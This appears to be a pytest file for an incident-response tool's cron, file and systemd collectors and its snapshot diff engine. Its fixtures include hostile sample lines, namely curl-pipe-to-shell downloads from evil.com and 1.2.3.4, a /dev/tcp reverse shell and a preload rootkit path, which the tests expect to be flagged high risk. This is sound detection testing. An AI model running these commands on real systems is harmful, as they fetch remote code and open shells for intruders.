"""M2 采集器解析层与 diff 引擎单测。"""
from __future__ import annotations

from ir_client.collectors.cron import parse_cron_content, scan_cron_command
from ir_client.collectors.files import annotate_files, parse_find_output
from ir_client.collectors.startup import (
    parse_list_timers, parse_systemctl_running, parse_systemctl_unit_files, scan_shell_risk,
)
from ir_client.core.snapshots import diff_snapshots

# ---------- files ----------

FIND_SAMPLE = """1764000000.1234567890|1024|root|755|/usr/bin/sample
1764000000.5|666|www-data|4755|/tmp/.hidden/evil
1764000100.0|2048|root|644|/var/www/html/shell.php
"""


def test_parse_find_output():
    files = parse_find_output(FIND_SAMPLE)
    assert len(files) == 3
    assert files[0]["path"] == "/usr/bin/sample"
    assert files[0]["size"] == 1024
    assert files[0]["owner"] == "root"
    # 路径含 | 时并入第 5 段（maxsplit 保护）
    weird = parse_find_output("1764000000.0|1|u|644|/tmp/a|b|c\n")
    assert weird[0]["path"] == "/tmp/a|b|c"


def test_annotate_files_risks():
    files = annotate_files(parse_find_output(FIND_SAMPLE), days=7, now_epoch=1764100000.0)
    by_path = {f["path"]: f for f in files}
    assert by_path["/tmp/.hidden/evil"]["risk_level"] == "high"       # 临时目录可执行 + SUID
    assert any("SUID" in r for r in by_path["/tmp/.hidden/evil"]["risks"])
    assert by_path["/var/www/html/shell.php"]["risk_level"] == "medium"  # web 脚本
    # now - mtime = 100000s > 86400s，不应标注 24h 内新增
    assert "24 小时内新增" not in by_path["/usr/bin/sample"]["risks"]


# ---------- startup ----------

UNIT_FILES = """UNIT FILE                                  PRESETS STATE
auditd.service                             enabled enabled
crond.service                              enabled enabled
evil-miner.service                         enabled enabled
3 unit files listed.
"""


def test_parse_systemctl_unit_files():
    services = parse_systemctl_unit_files(UNIT_FILES)
    assert len(services) == 3
    by_unit = {s["unit"]: s for s in services}
    assert by_unit["evil-miner.service"]["enabled"] is True


def test_parse_systemctl_running():
    text = """  UNIT                       LOAD   ACTIVE SUB     DESCRIPTION
  auditd.service             loaded active running Security Auditing Service
  evil-miner.service         loaded active running Evil
"""
    running = parse_systemctl_running(text)
    assert "evil-miner.service" in running
    assert "crond.service" not in running


TIMERS = """NEXT                        LEFT     LAST PASSED UNIT                  ACTIVATES
Fri 2026-11-27 16:00:00 CST 1h left  -    -      logrotate.timer        logrotate.service
Mon 2026-11-30 03:00:00 CST 2 days   -    -      evil.timer             evil-scan.service

1 timers listed.
"""


def test_parse_list_timers():
    timers = parse_list_timers(TIMERS)
    assert len(timers) == 2
    assert timers[0]["unit"] == "logrotate.timer"
    assert timers[0]["activates"] == "logrotate.service"
    assert timers[1]["unit"] == "evil.timer"


def test_scan_shell_risk():
    risks, level = scan_shell_risk("curl http://1.2.3.4/x.sh | sh\n", "/etc/rc.local")
    assert level == "high"
    assert any("下载并执行" in r for r in risks)
    risks, level = scan_shell_risk("/lib/evil.so\n", "/etc/ld.so.preload")
    assert level == "high"
    assert "rootkit" in risks[0]


# ---------- cron ----------

CRON_CONTENT = """# 每日备份
30 2 * * * /usr/sbin/backup
*/5 * * * * curl -s http://evil.com/c.sh | bash
0 0 * * * /tmp/.watchdog
"""


def test_parse_cron_content():
    entries = parse_cron_content(CRON_CONTENT, "crontab:root", "2026-11-01")
    assert len(entries) == 3
    by_cmd = {e["command"]: e for e in entries}
    evil = by_cmd["curl -s http://evil.com/c.sh | bash"]
    assert evil["risk_level"] == "high"
    wd = by_cmd["/tmp/.watchdog"]
    assert wd["risk_level"] == "high"
    backup = by_cmd["/usr/sbin/backup"]
    assert backup["risk_level"] == ""

    # /etc/crontab 带用户字段
    entries2 = parse_cron_content("5 0 * * * root /usr/bin/daily\n", "/etc/crontab")
    assert entries2[0]["run_as"] == "root"
    assert entries2[0]["command"] == "/usr/bin/daily"


def test_scan_cron_command():
    _, level = scan_cron_command("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1")
    assert level == "high"
    _, level = scan_cron_command("echo hi")
    assert level == ""


# ---------- diff 引擎 ----------

def _mk_snap(aid, modules):
    return {"id": aid, "host": "t", "created_at": "2026", "modules": modules}


def test_diff_snapshots():
    a = _mk_snap(1, {
        "processes": {"items": {"processes": [
            {"pid": 1, "ppid": 0, "user": "root", "cmdline": "/sbin/init"},
            {"pid": 100, "ppid": 1, "user": "root", "cmdline": "/usr/sbin/sshd"},
            {"pid": 200, "ppid": 1, "user": "www", "cmdline": "/tmp/old.cgi"},
        ]}},
        "cron": {"items": {"entries": [{"source": "crontab:root", "command": "/usr/bin/backup", "schedule": "30 2 * * *"}]}},
        "network": {"items": {"connections": [
            {"proto": "tcp", "lip": "0.0.0.0", "lport": 22, "state": "LISTEN"},
            {"proto": "tcp", "lip": "10.0.0.5", "rport": 443, "rip": "1.1.1.1", "state": "ESTABLISHED"},
        ]}},
    })
    b = _mk_snap(2, {
        "processes": {"items": {"processes": [
            {"pid": 1, "ppid": 0, "user": "root", "cmdline": "/sbin/init"},
            {"pid": 105, "ppid": 1, "user": "root", "cmdline": "/usr/sbin/sshd"},        # pid 变化
            {"pid": 300, "ppid": 1, "user": "root", "cmdline": "/tmp/.miner -o stratum+tcp://x"},  # 新增
        ]}},
        "cron": {"items": {"entries": [
            {"source": "crontab:root", "command": "/usr/bin/backup", "schedule": "30 2 * * *"},
            {"source": "crontab:root", "command": "/tmp/.watchdog", "schedule": "*/5 * * * *"},      # 新增
        ]}},
        "network": {"items": {"connections": [
            {"proto": "tcp", "lip": "0.0.0.0", "lport": 22, "state": "LISTEN"},
            {"proto": "tcp", "lip": "0.0.0.0", "lport": 4444, "state": "LISTEN"},                    # 新增监听
        ]}},
    })
    d = diff_snapshots(a, b)["diff"]
    assert d["processes"]["added"][0]["cmdline"].startswith("/tmp/.miner")
    assert d["processes"]["removed"][0]["cmdline"] == "/tmp/old.cgi"
    assert len(d["processes"]["changed"]) == 1                          # sshd pid 100→105
    assert d["cron"]["added"][0]["command"] == "/tmp/.watchdog"
    assert d["network_listen"]["added"][0]["lport"] == 4444
    assert d["network_listen"]["removed"] == []                          # ESTABLISHED 不参与 diff
